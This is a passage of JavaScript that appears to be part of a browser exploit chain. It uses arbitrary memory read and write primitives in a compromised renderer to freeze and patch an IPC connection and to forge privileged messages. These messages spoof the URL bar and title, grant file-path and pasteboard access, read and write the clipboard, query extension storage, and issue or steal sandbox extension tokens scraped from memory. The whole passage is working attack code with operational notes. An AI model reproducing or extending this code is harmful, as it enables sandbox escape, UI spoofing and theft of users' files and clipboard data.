        var patch = {
          enc: hx(enc), name: hx(name), dest: hx(destB), size: need,
          padded: paddedLen, bodyHex: bodyHex,
          rb: { name: hx(u16le(enc2.bytes, 0)),
                dest: hx(u64le(enc2.bytes, 8)),
                size: hx(u64le(enc2.bytes, 0x220)), bodyOk: true }
        };
        if (typeof opts.beforeRestore === "function") {
          var brRes = null, brErr = null;
          try {
            brRes = opts.beforeRestore({
              env: env, mem: mem, conn: conn, anchor: a, base: baseOut,
              candidate: candInfo, patch: patch, s0: s0, sf: sf
            });
          } catch (eBr) {
            brErr = String(eBr && eBr.message || eBr).slice(0, 160);
          }
          if (brErr !== null || (brRes && brRes.ok === false))
            return rollback("beforeRestore", { error: brErr, result: brRes });
        }
        var rz = mem.setBytes(conn + 0x48n, s0.connected, 1);
        if (!rz.ok) return fail("restore-write",
          { write: rz, note: "STAY_FROZEN_NO_WAKE", base: baseOut,
            candidate: candInfo, patch: patch });
        var sr = snapConn(mem, conn);
        if (!sr || sr.connected !== s0.connected || sr.valid !== 1 ||
            sr.pad49 !== s0.pad49 || sr.q40 !== s0.q40 || sr.lock !== 0 ||
            sr.pending !== 0n || sr.c4c !== 0) {
          return fail("restore-verify", { conn: brief(sr), base: baseOut,
            candidate: candInfo, patch: patch, note: "NO_WAKE" });
        }
        frozen = null;
        var wk = wake(opts);
        var sp = snapConn(mem, conn);
        var postErr = idleCheck(sp);
        var out = {
          ok: wk.ok && postErr === "",
          e: !wk.ok ? "wake" : (postErr ? "post" : undefined),
          base: baseOut, message: baseOut.message,
          anchor: baseOut.anchor, preWake: preWake,
          trigger: { trig: trig, depth: depth, names: names },
          freeze: { ok: true, conn: brief(sf) },
          candidate: candInfo,
          patch: patch,
          readback: patch.rb,
          restore: { ok: true, conn: brief(sr) },
          wake: wk,
          post: { ok: postErr === "", err: postErr, conn: brief(sp) },
          delivered: wk.ok && postErr === ""
        };
        return out;
      } catch (e) {
        var msgErr = String(e && e.message || e).slice(0, 200);
        if (frozen) {
          try {
            var fr = frozen;
            var rw = fr.mem.setBytes(fr.conn + 0x48n, fr.s0.connected, 1);
            var sv = (rw && rw.ok) ? snapConn(fr.mem, fr.conn) : null;
            var okRestore = !!(rw && rw.ok && sv &&
              sv.connected === fr.s0.connected && sv.valid === 1 &&
              sv.q40 === fr.s0.q40 && sv.pad49 === fr.s0.pad49);
            if (!okRestore) {
              return fail("throw", { m: msgErr, note: "STAY_FROZEN_NO_WAKE",
                restore: { ok: false, write: rw, conn: brief(sv) } });
            }
            var wkC = wake(fr.opts);
            return fail("throw", { m: msgErr,
              restore: { ok: true, conn: brief(sv) }, wake: wkC });
          } catch (eCatch) {
            return fail("throw", { m: msgErr, note: "STAY_FROZEN_NO_WAKE",
              restoreError: String(eCatch && eCatch.message || eCatch).slice(0, 120) });
          }
        }
        return fail("throw", { m: msgErr });
      }
    }
    function needAnchorEnv() {
      var env = makeEnv(win);
      if (env.e) return { e: env.e, detail: env };
      var g = coreGates(env);
      if (!g.ok) return { e: "gate", gates: g.gates, why: g.why };
      var a = anchorWith(env, g.mem);
      if (a.e) return { e: "anchor", detail: a };
      return { env: env, mem: g.mem, a: a, gates: g };
    }
    function title(text, opts) {
      opts = opts || {};
      var t = text == null ? "" : String(text);
      if (t.length > 0x3e00) return fail("len");
      var na = needAnchorEnv();
      if (na.e) return fail(na.e, na);
      var fr = opts.frameID != null ? coerceU64(opts.frameID) : na.a._frameID;
      if (fr === null) return fail("frameID");
      var body = recipes.title(na.a._pageID, fr, t);
      if (body.length > 0x1000) return fail("len");
      return send({ name: 0x0baf, dest: na.a._pageID, body: body }, opts);
    }
    function urlbar(url, opts) {
      opts = opts || {};
      var u = String(url == null ? "" : url);
      if (!u.length) return fail("url");
      if (/^file:/i.test(u)) return fail("file-url-refused",
        { note: "0x0bb3 kills the sender on a file: URL; never send file: early" });
      if (u.indexOf("\0") >= 0) return fail("url");
      var na = needAnchorEnv();
      if (na.e) return fail(na.e, na);
      var fr = opts.frameID != null ? coerceU64(opts.frameID) : na.a._frameID;
      if (fr === null) return fail("frameID");
      var body = recipes.urlbar(na.a._pageID, fr, u,
        opts.navType == null ? 0 : opts.navType);
      if (body.length > 0x1000) return fail("len");
      return send({ name: 0x0bb3, dest: na.a._pageID, body: body }, opts);
    }
    function grantPaths(paths, opts) {
      opts = opts || {};
      var ps;
      if (Array.isArray(paths)) ps = paths.slice();
      else if (paths == null || paths === "") return fail("paths");
      else ps = [paths];
      if (ps.length > 64) return fail("paths");
      for (var i = 0; i < ps.length; i++) {
        ps[i] = String(ps[i] == null ? "" : ps[i]);
        if (!ps[i].length || ps[i].charAt(0) !== "/" ||
            ps[i].indexOf("\0") >= 0) return fail("path", { i: i });
      }
      var ds = opts.dragStorage == null ? "general" : String(opts.dragStorage);
      if (!ds.length || ds.indexOf("\0") >= 0) return fail("dragStorage");
      var na = needAnchorEnv();
      if (na.e) return fail(na.e, na);
      var fr = opts.frameID != null ? coerceU64(opts.frameID) : na.a._frameID;
      if (fr === null) return fail("frameID");
      var body = recipes.grantPaths(na.a._pageID, fr, ps, ds);
      if (body.length > 0x1000) return fail("len");
      var r = send({ name: 0x0c01, dest: na.a._pageID, body: body }, opts);
      if (r && typeof r === "object") {
        r.paths = ps; r.dragStorage = ds;
        r.grant = { name: "0x0c01", dest: hx(na.a._pageID),
                    frameID: hx(fr), paths: ps, dragStorage: ds,
                    readOnlyExtension: ps.length > 0 ? true : undefined,
                    typesAndData: ps.length === 0 ? true : undefined,
                    network02f8: ps.length > 0 };
      }
      return r;
    }
    function grantPasteboard(name, opts) {
      opts = opts || {};
      var o = {};
      for (var k in opts) o[k] = opts[k];
      if (name != null) o.dragStorage = String(name);
      return grantPaths([], o);
    }
    function clipboardString(text, opts) {
      opts = opts || {};
      var t = text == null ? "" : String(text);
      if (t.indexOf("\0") >= 0) return fail("text");
      var ptype = opts.ptype || "public.utf8-plain-text";
      var pname = opts.name || "general";
      var dest = opts.dest != null ? coerceU64(opts.dest) : 0n;
      if (dest === null) return fail("dest");
      var body = recipes.clipboardString(dest, ptype, t, pname);
      if (body.length > 0x1000) return fail("len");
      return send({ name: 0x0f3f, dest: dest, body: body }, opts);
    }
    function clipboardURL(url, titleText, opts) {
      opts = opts || {};
      var u = url == null ? "" : String(url);
      var tt = titleText == null ? "" : String(titleText);
      if (!u.length || u.indexOf("\0") >= 0 || tt.indexOf("\0") >= 0)
        return fail("arg");
      var pname = opts.name || "general";
      var dest = opts.dest != null ? coerceU64(opts.dest) : 0n;
      if (dest === null) return fail("dest");
      var body = recipes.clipboardURL(dest, u, tt, pname);
      if (body.length > 0x1000) return fail("len");
      return send({ name: 0x0f40, dest: dest, body: body }, opts);
    }
    function webExtGetBackgroundPage(dest, replyId, opts) {
      var d = coerceU64(dest), r = coerceU64(replyId);
      if (d === null || r === null) return fail("arg");
      var body = recipes.webExtGetBackgroundPage(d, r);
      return send({ name: 0x0a24, dest: d, body: body }, opts || {});
    }
    function webExtActionGetTitle(dest, replyId, opts) {
      var d = coerceU64(dest), r = coerceU64(replyId);
      if (d === null || r === null) return fail("arg");
      var body = recipes.webExtActionGetTitle(d, r);
      return send({ name: 0x09d4, dest: d, body: body }, opts || {});
    }
    function webExtStorageGet(dest, pageProxy, dataType, keys, replyId, opts) {
      var d = coerceU64(dest), pp = coerceU64(pageProxy), r = coerceU64(replyId);
      if (d === null || pp === null || r === null) return fail("arg");
      var body = recipes.webExtStorageGet(d, pp, dataType, keys, r);
      return send({ name: 0x0a41, dest: d, body: body }, opts || {});
    }
    function consumeSandboxExtension(token, opts) {
      opts = opts || {};
      try {
        var bytes;
        if (token && typeof token === "object" && token.token != null)
          token = token.token;
        if (typeof token === "string") {
          if (token.indexOf("\0") >= 0) return fail("token-nul");
          bytes = new Uint8Array(token.length + 1);
          for (var i = 0; i < token.length; i++) bytes[i] = token.charCodeAt(i) & 0xff;
          bytes[token.length] = 0;
        } else {
          var b = bytesOf(token);
          if (!b) return fail("token");
          bytes = new Uint8Array(b.length + 1);
          bytes.set(b, 0);
        }
        if (bytes.length < 2 || bytes.length > B2_LAYOUT.STAGE_LEN - 1)
          return fail("token-len", { len: bytes.length });
        var b2 = b2api || (win && win.sys && win.sys.b2) || null;
        if (!b2 || typeof b2.call !== "function")
          return fail("no-b2");
        var r = b2.call("sandboxConsume", {
          x0: "h+" + hx(B2_LAYOUT.STAGE), x1: 1n, x2: 0n, x3: 0n, x4: 0n, x5: 0n
        }, {
          prepare: function (ctx) {
            return ctx.writeBytes(B2_LAYOUT.STAGE, bytes);
          }
        });
        if (!r.ok) return r;
        var cap = r.captured || {};
        var raw = cap.raw ? BigInt(cap.raw) : null;
        var out = {
          ok: false, tokenLen: bytes.length - 1,
          target: r.target, captured: cap, regs: r.regs,
          layout: r.layout, post: r.post, xe: r.xe
        };
        if (cap.isNaN || raw === null || cap.type !== "number") {
          out.e = "handle";
          out.handle = null;
          out.note = "consume returned raw -1/NaN or non-number (invalid/expired token)";
          return out;
        }
        out.handleHex = hx(raw);
        if (raw === 0n) {
          out.e = "invalid";
          out.handle = 0;
          out.note = "literal 'invalid' token returns 0";
          return out;
        }
        if (raw === U64) {
          out.e = "denied";
          out.handle = -1;
          return out;
        }
        out.ok = raw >= 1n;
        out.handle = raw <= 0x1fffffffffffffn ? Number(raw) : raw.toString();
        return out;
      } catch (e) {
        return fail("throw", { m: String(e && e.message || e).slice(0, 120) });
      }
    }
    function issueSandboxExtension(className, path, flags, opts) {
      opts = opts || {};
      try {
        var cls = String(className == null ? "" : className);
        var p = String(path == null ? "" : path);
        if (!cls.length || cls.indexOf("\0") >= 0) return fail("class");
        if (!p.length || p.charAt(0) !== "/" || p.indexOf("\0") >= 0)
          return fail("path");
        var fl = flags == null ? 0 : Number(flags);
        if (fl !== 0) return fail("flags", { flags: fl,
          note: "file-issue flags must be 0 (canonical/prefix bits rejected)" });
        var cb = new Uint8Array(cls.length + 1);
        for (var i = 0; i < cls.length; i++) cb[i] = cls.charCodeAt(i) & 0xff;
        var pb = new Uint8Array(p.length + 1);
        for (var j = 0; j < p.length; j++) pb[j] = p.charCodeAt(j) & 0xff;
        var CLS = B2_LAYOUT.STAGE, PATH = B2_LAYOUT.STAGE + 0x100;
        if (cls.length > 0xff || PATH + pb.length > B2_LAYOUT.STAGE + B2_LAYOUT.STAGE_LEN)
          return fail("len");
        var b2 = b2api || (win && win.sys && win.sys.b2) || null;
        if (!b2 || typeof b2.call !== "function") return fail("no-b2");
        var r = b2.call("sandboxIssueFile", {
          x0: "h+" + hx(CLS), x1: "h+" + hx(PATH), x2: BigInt(fl),
          x3: 0n, x4: 0n, x5: 0n
        }, {
          prepare: function (ctx) {
            return ctx.writeBytes(CLS, cb) && ctx.writeBytes(PATH, pb);
          }
        });
        if (!r.ok) return r;
        var cap = r.captured || {};
        var raw = cap.raw ? BigInt(cap.raw) : null;
        var out = { ok: false, className: cls, path: p, flags: fl,
                    target: r.target, captured: cap, regs: r.regs,
                    layout: r.layout, post: r.post, xe: r.xe };
        if (cap.isNaN || raw === null || cap.type !== "number" ||
            raw === 0n || raw === U64 || raw < 0x10000n || raw >= 0x8000000000n) {
          out.e = "issue";
          out.note = "issue_file returned NULL/error (held-set/class/path rule)";
          return out;
        }
        var rawp = normPtr(raw);
        if (!isAddr(rawp)) {
          out.e = "issue-ptr";
          out.note = "issue_file returned an invalid/non-pointer token address";
          return out;
        }
        out.tokenPtr = hx(rawp);
        var env = makeEnv(win);
        if (env.e) return fail(env.e, env);
        var g = coreGates(env);
        if (!g.ok) return fail("gate", { gates: g.gates });
        var tb = g.mem.readBytes(rawp, 0x700);
        if (!tb.ok) return fail("token-read", { detail: tb });
        var len = 0;
        while (len < tb.bytes.length && tb.bytes[len] !== 0) len++;
        var tok = "";
        for (var k = 0; k < len; k++) tok += String.fromCharCode(tb.bytes[k]);
        out.ok = true;
        out.token = tok;
        out.tokenLen = len;
        out.parsed = parseSandboxToken(tok);
        return out;
      } catch (e) {
        return fail("throw", { m: String(e && e.message || e).slice(0, 120) });
      }
    }
    function readMemChunked(mem, addr, len) {
      if (!(len >= 0 && len <= 0x4000)) return { ok: false, e: "len", len: len };
      var out = new Uint8Array(len), off = 0;
      while (off < len) {
        var n = Math.min(0x1000, len - off);
        var r = mem.readBytes(addr + BigInt(off), n);
        if (!r.ok) return r;
        for (var i = 0; i < n; i++) out[off + i] = r.bytes[i];
        off += n;
      }
      return { ok: true, bytes: out };
    }
    function isLowerHex64(b, off) {
      if (off < 0 || off + 64 > b.length) return false;
      for (var i = 0; i < 64; i++) {
        var c = b[off + i];
        if (!((c >= 48 && c <= 57) || (c >= 97 && c <= 102))) return false;
      }
      return true;
    }
    function parseIncoming0dfbTokens(body, meta) {
      var out = [], seen = {}, count = 0;
      for (var s = 8; s + 65 <= body.length && count < 16; s++) {
        if (body[s + 64] !== 59 || !isLowerHex64(body, s)) continue;
        var lq = u64le(body, s - 8);
        if (lq <= 64n || lq > BigInt(body.length - s)) continue;
        var tlen = Number(lq), end = s + tlen;
        while (end > s && body[end - 1] === 0) end--;
        if (end - s < 65) continue;
        var tok = "";
        for (var k = s; k < end; k++) tok += String.fromCharCode(body[k]);
        if (seen[tok]) continue;
        var parsed = parseSandboxToken(tok);
        if (!parsed || !parsed.ok) continue;
        seen[tok] = 1;
        out.push({
          index: out.length, source: "incoming-0xdfb",
          bodyOffset: s, bodyLen: end - s, len: tlen,
          token: tok, parsed: parsed,
          raw: { impl: null, buf: null, handle: null,
                 slot: meta.slot, dec: meta.dec,
                 bptr: meta.bptr, bsz: meta.bsz }
        });
        count++;
      }
      return out;
    }
    function readIncomingGrantTokens(na) {
      try {
        var env = na.env, mem = na.mem, a = na.a;
        var hdr0 = mem.readBytes(a._conn + 0x60n, 0x30);
        if (!hdr0.ok) return { ok: false, e: "incoming-header", detail: hdr0 };
        function hdrFields(b) {
          return { start: u64le(b, 8), end: u64le(b, 16), mask: u64le(b, 24),
                   buf: u64le(b, 32), cap: u64le(b, 40) & 0xffffffffn };
        }
        var f = hdrFields(hdr0.bytes);
        var meta = { start: hx(f.start), end: hx(f.end), mask: hx(f.mask),
                     buf: hx(f.buf), cap: hx(f.cap), depth: 0, tokens: [] };
        var buf = normPtr(f.buf);
        if (!isAddr(buf) || f.cap === 0n || f.mask === 0n ||
            (f.mask & (f.mask + 1n)) !== 0n)
          return { ok: false, e: "incoming-empty", incoming: meta };
        var depth = Number((f.end - f.start) & f.mask);
        if (!(depth > 0)) return { ok: false, e: "incoming-empty", incoming: meta };
        if (depth > 32) depth = 32;
        meta.depth = depth;
        for (var i = 0; i < depth && meta.tokens.length < 16; i++) {
          var idx = (f.start + BigInt(i)) & f.mask;
          var dpRaw = readQ(env, mem, buf + idx * 8n);
          if (dpRaw == null) continue;
          var dp = normPtr(dpRaw);
          if (!isAddr(dp)) continue;
          var db = mem.readBytes(dp, 0x58);
          if (!db.ok) continue;
          var flags = db.bytes[0x30], name = u16le(db.bytes, 0x32),
              dest = u64le(db.bytes, 0x38);
          if (name !== 0x0dfb || dest !== a._pageID || flags !== 0) continue;
          var bptrRaw = u64le(db.bytes, 0), bptr = normPtr(bptrRaw),
              bsz = u64le(db.bytes, 8);
          if (!isAddr(bptr) || bsz < 16n || bsz > 0x4000n) continue;
          var br = readMemChunked(mem, bptr, Number(bsz));
          if (!br.ok) continue;
          var toks = parseIncoming0dfbTokens(br.bytes, {
            slot: i, dec: hx(dp), bptr: hx(bptr), bsz: Number(bsz)
          });
          for (var ti = 0; ti < toks.length && meta.tokens.length < 16; ti++) {
            var t = toks[ti];
            t.index = meta.tokens.length;
            meta.tokens.push(t);
          }
        }
        var hdr1 = mem.readBytes(a._conn + 0x60n, 0x30);
        if (!hdr1.ok) return { ok: false, e: "incoming-header", detail: hdr1 };
        var f1 = hdrFields(hdr1.bytes);
        if (f1.start !== f.start || f1.end !== f.end ||
            f1.mask !== f.mask || f1.buf !== f.buf || f1.cap !== f.cap)
          return { ok: false, e: "incoming-changed", incoming: meta };
        if (!meta.tokens.length)
          return { ok: false, e: "incoming-no-token", incoming: meta };
        return { ok: true, incoming: meta, tokens: meta.tokens };
      } catch (e) {
        return { ok: false, e: "incoming-throw",
                 m: String(e && e.message || e).slice(0, 120) };
      }
    }
    function readGrantTokens(opts) {
      try {
        opts = opts || {};
        var na = needAnchorEnv();
        if (na.e) return fail(na.e, na);
        var pumpRes = null;
        if ((opts.pump === true || opts.pumpIncoming === true) &&
            opts.source !== "vector") {
          pumpRes = pumpIncoming({
            expectName: 0x0dfb, expectDest: na.a._pageID,
            expectBodyIncludes: opts.expectBodyIncludes,
            maxIters: opts.maxIters, timeoutMs: opts.timeoutMs
          });
        }
        var mem = na.mem, webPage = na.a._webPage;
        var vh = mem.readBytes(webPage + 0x2f8n, 16);
        if (!vh.ok) return fail("vector-read", { detail: vh });
        var dataPtr = u64le(vh.bytes, 0);
        var cap = u32le(vh.bytes, 8);
        var size = u32le(vh.bytes, 0x0c);
        var tagB = mem.readBytes(webPage + 0x308n, 1);
        var tag = tagB.ok ? tagB.bytes[0] : null;
        var out = {
          ok: false, source: "none", webPage: hx(webPage), dataPtr: hx(dataPtr),
          cap: cap, size: size, tag: tag, tokens: [], incoming: null,
          pump: pumpRes
        };
        if (opts.source !== "incoming" && tag === 1 && size > 0) {
          if (size > 64) { out.e = "size"; return out; }
          if (cap === 0 || cap > 64) { out.e = "cap"; return out; }
          if (size > cap) { out.e = "size-cap"; return out; }
          var dp = normPtr(dataPtr);
          if (!isAddr(dp)) { out.e = "data-ptr"; return out; }
          for (var i = 0; i < size; i++) {
            var implRaw = readQ(na.env, mem, dp + BigInt(i) * 8n);
            if (implRaw == null) { out.tokens.push({ index: i, e: "impl-null" }); continue; }
            var impl = normPtr(implRaw);
            if (!isAddr(impl)) { out.tokens.push({ index: i, e: "impl-ptr" }); continue; }
            var bufRaw = readQ(na.env, mem, impl);
            var handleRaw = readQ(na.env, mem, impl + 8n);
            if (bufRaw == null) { out.tokens.push({ index: i, e: "buf-null" }); continue; }
            var bufPtr = normPtr(bufRaw);
            if (!isAddr(bufPtr)) { out.tokens.push({ index: i, e: "buf-ptr" }); continue; }
            var lenRaw = readQ(na.env, mem, bufPtr + 8n);
            if (lenRaw == null || lenRaw < 1n || lenRaw > 0x700n) {
              out.tokens.push({ index: i, e: "token-len", len: hx(lenRaw) });
              continue;
            }
            var tb = mem.readBytes(bufPtr + 0x10n, Number(lenRaw));
            if (!tb.ok) { out.tokens.push({ index: i, e: "read", detail: tb }); continue; }
            var n = 0;
            while (n < tb.bytes.length && tb.bytes[n] !== 0) n++;
            var tok = "";
            for (var j = 0; j < n; j++) tok += String.fromCharCode(tb.bytes[j]);
            out.tokens.push({
              index: i, source: "vector", impl: hx(impl), buf: hx(bufPtr),
              len: Number(lenRaw), handle: hx(handleRaw), token: tok,
              parsed: parseSandboxToken(tok)
            });
          }
          if (out.tokens.some(function (t) { return t && t.token; })) {
            out.ok = true; out.source = "vector";
            return out;
          }
        } else if (opts.source === "vector" && (tag !== 1 || size === 0)) {
          out.e = size === 0 ? "no-tokens" : "tag";
          out.note = "PerformDragOperation token vector not populated (tag/size)";
          return out;
        }
        if (opts.source !== "vector") {
          var inc = readIncomingGrantTokens(na);
          out.incoming = inc.incoming || { e: inc.e, m: inc.m };
          if (inc.ok && inc.tokens && inc.tokens.length) {
            out.ok = true; out.source = "incoming-0xdfb";
            out.tokens = inc.tokens;
            out.e = undefined;
            return out;
          }
          if (inc.e && inc.e !== "incoming-empty" && inc.e !== "incoming-no-token")
            out.incoming.e = inc.e;
        }
        out.e = "no-tokens";
        out.note = "no vector token and no incoming 0xdfb token (async UI turn not landed)";
        return out;
      } catch (e) {
        return fail("throw", { m: String(e && e.message || e).slice(0, 120) });
      }
    }
    function alignUp(n, a) { return (n + a - 1) & ~(a - 1); }
    function scanIncomingFor(na, expectName, expectDest, expectBodyIncludes) {
      try {
        var env = na.env, mem = na.mem, conn = na.a._conn;
        var h0 = mem.readBytes(conn + 0x60n, 0x30);
        if (!h0.ok) return { e: "incoming-header", detail: h0 };
        function fields(b) {
          return { start: u64le(b, 8), end: u64le(b, 16), mask: u64le(b, 24),
                   buf: u64le(b, 32), cap: u64le(b, 40) & 0xffffffffn };
        }
        var f = fields(h0.bytes);
        var meta = { start: hx(f.start), end: hx(f.end), mask: hx(f.mask),
                     buf: hx(f.buf), cap: hx(f.cap), depth: 0, found: false };
        var buf = normPtr(f.buf);
        if (!isAddr(buf) || f.cap === 0n || f.mask === 0n ||
            (f.mask & (f.mask + 1n)) !== 0n)
          return { ok: true, found: false, incoming: meta };
        var depth = Number((f.end - f.start) & f.mask);
        if (!(depth >= 0)) depth = 0;
        if (depth > 64) depth = 64;
        meta.depth = depth;
        var found = null;
        for (var i = 0; i < depth && !found; i++) {
          var idx = (f.start + BigInt(i)) & f.mask;
          var dpRaw = readQ(env, mem, buf + idx * 8n);
          if (dpRaw == null) continue;
          var dp = normPtr(dpRaw);
          if (!isAddr(dp)) continue;
          var db = mem.readBytes(dp, 0x58);
          if (!db.ok) continue;
          var flags = db.bytes[0x30], name = u16le(db.bytes, 0x32),
              dest = u64le(db.bytes, 0x38);
          if (expectName !== null && name !== expectName) continue;
          if (expectDest !== null && dest !== expectDest) continue;
          if (flags !== 0) continue;
          var bptrRaw = u64le(db.bytes, 0), bptr = normPtr(bptrRaw),
              bsz = u64le(db.bytes, 8);
          if (!isAddr(bptr) || bsz < 16n || bsz > 0x4000n) continue;
          var br = readMemChunked(mem, bptr, Number(bsz));
          if (!br.ok) continue;
          if (expectBodyIncludes != null && expectBodyIncludes !== "") {
            var needle = String(expectBodyIncludes);
            if (needle.indexOf("\0") >= 0) return { e: "expectBodyIncludes" };
            var hit = false;
            for (var bi = 0; bi + needle.length <= br.bytes.length; bi++) {
              var mok = true;
              for (var bj = 0; bj < needle.length; bj++) {
                if (br.bytes[bi + bj] !== (needle.charCodeAt(bj) & 0xff)) {
                  mok = false; break;
                }
              }
              if (mok) { hit = true; break; }
            }
            if (!hit) continue;
          }
          found = { slot: i, dec: hx(dp), bptr: hx(bptr), bsz: Number(bsz),
                    flags: flags, name: name, dest: hx(dest),
                    body: br.bytes, bodyHex: hexOf(br.bytes) };
        }
        var h1 = mem.readBytes(conn + 0x60n, 0x30);
        if (!h1.ok) return { e: "incoming-header", detail: h1 };
        var f1 = fields(h1.bytes);
        if (f1.start !== f.start || f1.end !== f.end ||
            f1.mask !== f.mask || f1.buf !== f.buf || f1.cap !== f.cap)
          return { e: "incoming-changed", incoming: meta };
        return { ok: true, found: !!found, message: found, incoming: meta };
      } catch (e) {
        return { e: "incoming-throw", m: String(e && e.message || e).slice(0, 120) };
      }
    }
    function pumpIncoming(opts) {
      opts = opts || {};
      try {
        var expectName = opts.expectName != null ? Number(opts.expectName) : null;
        var expectDest = opts.expectDest != null ? coerceU64(opts.expectDest) : null;
        var expectBodyIncludes = opts.expectBodyIncludes != null ?
          String(opts.expectBodyIncludes) : null;
        if (expectName !== null && !(expectName >= 0 && expectName <= 0xffff))
          return fail("expectName");
        if (opts.expectDest != null && expectDest === null)
          return fail("expectDest");
        if (expectBodyIncludes !== null && expectBodyIncludes.indexOf("\0") >= 0)
          return fail("expectBodyIncludes");
        var maxIters = opts.maxIters == null ? 400 : Number(opts.maxIters);
        if (!(maxIters >= 1 && maxIters <= 2000)) return fail("maxIters");
        var timeoutMs = opts.timeoutMs == null ? 900 : Number(opts.timeoutMs);
        if (!(timeoutMs >= 0 && timeoutMs <= 5000)) return fail("timeoutMs");
        var na = needAnchorEnv();
        if (na.e) return fail(na.e, na);
        var s0 = snapConn(na.mem, na.a._conn);
        if (!s0 || s0.valid !== 1 || s0.connected !== 1)
          return fail("conn", { conn: brief(s0) });
        var t0 = Date.now(), iters = 0, retries = 0, last = null;
        for (var i = 0; i < maxIters; i++) {
          var sc = scanIncomingFor(na, expectName, expectDest, expectBodyIncludes);
          if (sc.e === "incoming-changed") {
            retries++;
            last = sc.incoming;
            if (i + 1 >= maxIters) break;
            continue;
          }
          if (sc.e) return fail(sc.e, { incoming: sc.incoming, iters: iters,
                                        retries: retries });
          if (sc.found)
            return { ok: true, found: true, iters: iters, retries: retries,
                     ms: Date.now() - t0, message: sc.message,
                     incoming: sc.incoming };
          last = sc.incoming;
          if (Date.now() - t0 >= timeoutMs) break;
          var wk = wake({ wake: opts.wake });
          iters++;
          if (!wk.ok)
            return fail("wake", { wake: wk, iters: iters, retries: retries,
                                  incoming: last });
          var s = snapConn(na.mem, na.a._conn);
          if (!s || s.valid !== 1 || s.connected !== 1)
            return fail("conn", { conn: brief(s), iters: iters,
                                  retries: retries, incoming: last });
        }
        return fail("timeout", { iters: iters, retries: retries,
                                 ms: Date.now() - t0, incoming: last });
      } catch (e) {
        return fail("throw", { m: String(e && e.message || e).slice(0, 120) });
      }
    }
    function decodeStringAt(b, off) {
      if (off < 0 || off + 5 > b.length) return { e: "bounds" };
      var len = u32le(b, off);
      if (len === 0xffffffff)
        return { ok: true, value: null, isNull: true, next: off + 4 };
      if (off + 5 + len > b.length)
        return { e: "bounds-len", len: len, off: off };
      var is8 = b[off + 4], next = off + 5 + len;
      if (is8) {
        var s = "";
        for (var i = 0; i < len; i++) s += String.fromCharCode(b[off + 5 + i]);
        return { ok: true, value: s, isNull: false, next: next };
      }
      if (len % 2) return { e: "utf16-len" };
      var s2 = "";
      for (var j = 0; j < len; j += 2)
        s2 += String.fromCharCode(b[off + 5 + j] | (b[off + 5 + j + 1] << 8));
      return { ok: true, value: s2, isNull: false, next: next };
    }
    function decodeVectorStringsAt(b, off) {
      var a = alignUp(off, 8);
      if (a + 8 > b.length) return { e: "bounds" };
      var cnt = u64le(b, a);
      if (cnt > 1024n) return { e: "count", count: hx(cnt) };
      var n = Number(cnt), pos = a + 8, out = [];
      for (var i = 0; i < n; i++) {
        pos = alignUp(pos, 4);
        var s = decodeStringAt(b, pos);
        if (!s.ok) return s;
        out.push(s.value); pos = s.next;
      }
      return { ok: true, value: out, next: pos };
    }
    function decodeOptionalDoubleAt(b, off) {
      if (off >= b.length) return { e: "bounds" };
      if (!b[off]) return { ok: true, present: false, value: null, next: off + 1 };
      var a = alignUp(off + 1, 8);
      if (a + 8 > b.length) return { e: "bounds" };
      var dv = new DataView(b.buffer, b.byteOffset + a, 8);
      return { ok: true, present: true, value: dv.getFloat64(0, true), next: a + 8 };
    }
    function parsePasteboardItemInfo(b, off) {
      var r1 = decodeVectorStringsAt(b, off); if (!r1.ok) return r1; off = r1.next;
      var r2 = decodeVectorStringsAt(b, off); if (!r2.ok) return r2; off = r2.next;
      var r3 = decodeVectorStringsAt(b, off); if (!r3.ok) return r3; off = r3.next;
      off = alignUp(off, 4);
      var r4 = decodeStringAt(b, off); if (!r4.ok) return r4; off = r4.next;
      var w = decodeOptionalDoubleAt(b, off); if (!w.ok) return w; off = w.next;
      var h = decodeOptionalDoubleAt(b, off); if (!h.ok) return h; off = h.next;
      if (off + 1 > b.length) return { e: "bounds" };
      var isNonText = !!b[off]; off += 1;
      if (off + 1 > b.length) return { e: "bounds" };
      var containsFile = !!b[off]; off += 1;
      var r5 = decodeVectorStringsAt(b, off); if (!r5.ok) return r5; off = r5.next;
      if (off + 1 > b.length) return { e: "bounds" };
      var style = b[off]; off += 1;
      return { ok: true, next: off, value: {
        pathsForFileUpload: r1.value,
        platformTypesForFileUpload: r2.value,
        platformTypesByFidelity: r3.value,
        suggestedFileName: r4.value,
        preferredPresentationSize: { width: w.value, height: h.value },
        isNonTextType: isNonText,
        containsFileURLAndFileUploadContent: containsFile,
        webSafeTypesByFidelity: r5.value,
        preferredPresentationStyle: style
      } };
    }
    function parseSyncReplyPayload(name, b) {
      try {
        if (name === 0x11b3) {
          if (b.length < 8) return { ok: false, e: "short" };
          var q = u64le(b, 0);
          var signed = (q >= 0x8000000000000000n) ? q - 0x10000000000000000n : q;
          return { ok: true, kind: "i64", changeCountHex: hx(q),
                   changeCount: signed <= 0x1fffffffffffffn ? Number(signed) : String(signed),
                   signedHex: hx(signed) };
        }
        if (name === 0x11b7) {
          var s = decodeStringAt(b, 0);
          if (!s.ok) return { ok: false, e: s.e, detail: s };
          return { ok: true, kind: "String", value: s.value,
                   isNull: s.isNull, next: s.next };
        }
        if (name === 0x11b9) {
          var v = decodeVectorStringsAt(b, 0);
          if (!v.ok) return { ok: false, e: v.e, detail: v };
          return { ok: true, kind: "Vector<String>", value: v.value, next: v.next };
        }
        if (name === 0x11bc) {
          return { ok: true, kind: "SharedBuffer-raw", rawHex: hexOf(b),
                   rawLen: b.length, note: "raw payload framing captured; parse offline" };
        }
        if (name === 0x11ae) {
          if (b.length < 1) return { ok: false, e: "short" };
          if (!b[0]) return { ok: true, kind: "optional<Vector<PasteboardItemInfo>>",
                              present: false, value: null, next: 1 };
          var a = alignUp(1, 8);
          if (a + 8 > b.length) return { ok: false, e: "bounds" };
          var cnt = u64le(b, a);
          if (cnt > 256n) return { ok: false, e: "count", count: hx(cnt) };
          var n = Number(cnt), pos = a + 8, items = [];
          for (var i = 0; i < n; i++) {
            var it = parsePasteboardItemInfo(b, pos);
            if (!it.ok) return { ok: false, e: "item:" + it.e, index: i, detail: it };
            items.push(it.value); pos = it.next;
          }
          return { ok: true, kind: "optional<Vector<PasteboardItemInfo>>",
                   present: true, value: items, next: pos };
        }
        return { ok: false, e: "unknown-name", name: hx(name) };
      } catch (e) {
        return { ok: false, e: "throw", m: String(e && e.message || e).slice(0, 120) };
      }
    }
    function sendSyncRead(msg, opts) {
      try {
        if (!msg || typeof msg !== "object") return fail("message");
        var o = {};
        for (var k in msg) if (k !== "body") o[k] = msg[k];
